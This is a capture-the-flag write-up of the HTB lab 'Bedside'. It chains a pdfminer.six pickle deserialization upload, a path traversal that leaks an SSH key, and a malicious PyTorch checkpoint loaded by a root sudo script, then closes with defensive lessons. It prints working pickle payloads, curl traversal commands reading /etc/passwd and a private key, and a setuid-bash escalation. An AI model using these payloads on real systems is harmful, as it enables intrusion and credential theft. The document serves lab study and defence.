# Bedside: Technical Writeup (Public Copy)

**Target:** HTB Bedside, Medium Linux (OpenSSH 10.0p2, Apache 2.4.68 on Debian) · **Authorized lab exercise only**
**Chain:** hidden research vhost with an unauthenticated upload, `pdfminer.six` CMap pickle deserialization in a PDF worker, a path traversal in an internal development server that leaks an SSH key, and a root-owned training script that loads an attacker-written PyTorch checkpoint.

> Public writeups supplied the route and the CVE identifiers. Every step below was re-executed against the assigned lab host. Keys, credentials and flags are redacted.

## 1. Reconnaissance

Only two ports answered: 22 (OpenSSH 10.0p2) and 80 (Apache 2.4.68). Port 3000 appeared in scans as filtered, which matters later.

The IP answers with a 301 to `bedside.htb`, so the main site is a virtual host. It is a small clinic brochure site with no application workflow: content discovery returns the PHP entry point and stock Apache paths, nothing interactive.

Virtual host fuzzing is where the engagement turns:

```bash
ffuf -u http://bedside.htb/ -H 'Host: FUZZ.bedside.htb' \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -ac
```

One honest note about that scan: unknown vhosts on this box are not a clean 404. They 301 to the main site, and each response is a few bytes longer than the last because the hostname is echoed in the body, so size filtering produces false positives. Filter on final status and page title instead.

`research.bedside.htb` returns a different application: a medical research portal that accepts JPEG, PNG, TIFF, DICOM, PDFs and archives without authentication, and states that some formats are converted before training. Two details confirm the conversion is server side and Python based: the upload response carries `X-Powered-By: pdfminer.six`, and the form field is `uploadFile`.

That header is the whole foothold. PDF conversion by `pdfminer.six`, in a background worker, on files an anonymous user supplies.

## 2. Foothold: CVE-2025-64512

`pdfminer.six` resolves CMap resources named by a PDF font's `/Encoding` entry, and in the affected versions it deserialises those CMap files with pickle. A PDF can therefore point an encoding at a path on disk that happens to be an attacker-supplied compressed pickle, and the parser executes it when it converts the document.

Two mechanics matter for a reliable exploit:

1. **The suffix.** pdfminer appends `.pickle.gz` itself, so the referenced name has to be uploaded twice: once as `pwn.pickle.gz` and once as `pwn.pickle.gz.pickle.gz`.
2. **The path encoding.** The `/Encoding` value is a PDF name, so `/` cannot appear literally. Each slash is written as `#2F`, and the value is prefixed with `/`.

The pickle only needs `__reduce__`:

```python
class RCE:
    def __reduce__(self):
        return (eval, ("(__import__('os').system('bash -c \\'...\\''), {})[1]",))
```

A callback first is worth the extra round trip, because it proves execution and names the user. It arrived within the worker's 30 second pass:

```text
GET /dWlkPTk4OChkYXRhd3JhbmdsZXIpIGdpZD0xMDAxKGRhdGFvcHMpIGdyb3Vwcz0xMDAxKGRhdGFvcHMpCg==
# base64: uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

Swapping the callback for a reverse shell gives a session as `datawrangler` inside the `data-wrangler` container. The uploads are also readable over HTTP at `/uploads/<name>`, which makes path guessing unnecessary once the worker directory is known.

## 3. Container to host: the internal image viewer

The container is deliberately boring: no capabilities, no Docker socket, and `/datastore` is a shared volume with the host holding `checkpoints/`, `models/`, `processed/`, `raw/`, `staging/` and `logs/`. Port 3000 on the Docker gateway is reachable from inside:

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://172.17.0.1:3000/    # 200
```

The service is a "Bedside Clinic - Image Viewer" development build. It resolves requested assets through a path traversal, so `--path-as-is` reads outside its root:

```bash
curl --path-as-is -s 'http://172.17.0.1:3000/../../../../etc/passwd'
curl --path-as-is -s 'http://172.17.0.1:3000/../../../../home/developer/.ssh/id_rsa'
```

`/etc/passwd` shows one human account, `developer`, with `/bin/bash`. The second request returns that account's private key, because the key is world readable and the traversal reaches it. The writeups tunnel this with chisel; running the request from inside the container is equivalent and needs no extra binary, provided the key is moved off the terminal (a second listener and base64 avoids printing it).

SSH as `developer` yields `user.txt`.

## 4. Privilege escalation: the checkpoint

`developer` has one sudo right:

```text
(ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

The trainer is a MONAI script whose data flow is `staging/` to `processed/` to a DataLoader. It finds the newest `*.pt` in `/datastore/checkpoints` and loads it through MONAI's `CheckpointLoader`, which calls `torch.load(..., weights_only=False)`. That is CVE-2025-58756: a checkpoint is pickle, and pickle executes on load, as root.

`developer` cannot write `/datastore`, but `datawrangler` can. The split between the two identities is the intended design, and it is the vulnerability: an unprivileged container mount is the input to a root-owned deserialiser.

Three obstacles make the exploit require a little care.

**The watcher fights the dataloader.** The PDF worker drops 1-byte `.txt` files into `staging/`, and `txt` is in the trainer's `ALLOWED_EXTS`. They get promoted into `processed/` and the image loader fails on them, which crashes the trainer **before** it reaches the checkpoint. A 0.5 second cleanup loop inside the container keeps both directories clean during the run, and a valid image has to be seeded so the model can infer its input size.

**Torch is not installed in the container**, so the checkpoint cannot be produced with `torch.save` in place. It has to be a real torch archive: a zip containing `archive/data.pkl` and `archive/version`.

**A raw pickle still executes, but it looks like a failure.** Passing a plain pickle returns `RuntimeError: Invalid magic number; corrupt file?` while the payload has already run, because `_legacy_load` unpickles once to read the magic number before validating it. Reading only the exception text leads to the wrong conclusion.

The payload runs as root:

```python
class Evil:
    def __reduce__(self):
        return (os.system, ("chmod +s /bin/bash",))
```

Then:

```bash
sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py
/bin/bash -p -c 'id; cat /root/root.txt'    # euid=0(root)
```

## 5. Defensive takeaways

- Do not parse uploaded documents in the same trust domain as anything sensitive. Conversion should be a sandboxed, network-denied, ephemeral job.
- Pin and patch parsers. `pdfminer.six` CMap loading was deserialising data, and a header advertises the library to anyone who asks.
- A path traversal in an internal service is a credential disclosure when private keys live in user home directories. Keep keys at `0600`, and never serve a development server to a container network.
- Shared volumes invert the container boundary. If a container can write data that a root process later deserialises, the container is effectively root.
- `weights_only=False` is remote code execution by design. Model artifacts are executable content: load them with `weights_only=True`, verify signatures, and never read them from a path an unprivileged account can write.
- `NOPASSWD` sudo on a script is only as safe as everything that script reads.

## Evidence handling

Flags were stored only in the local workspace and submitted through the authorized lab interface. No private key, credential or flag value appears in this document.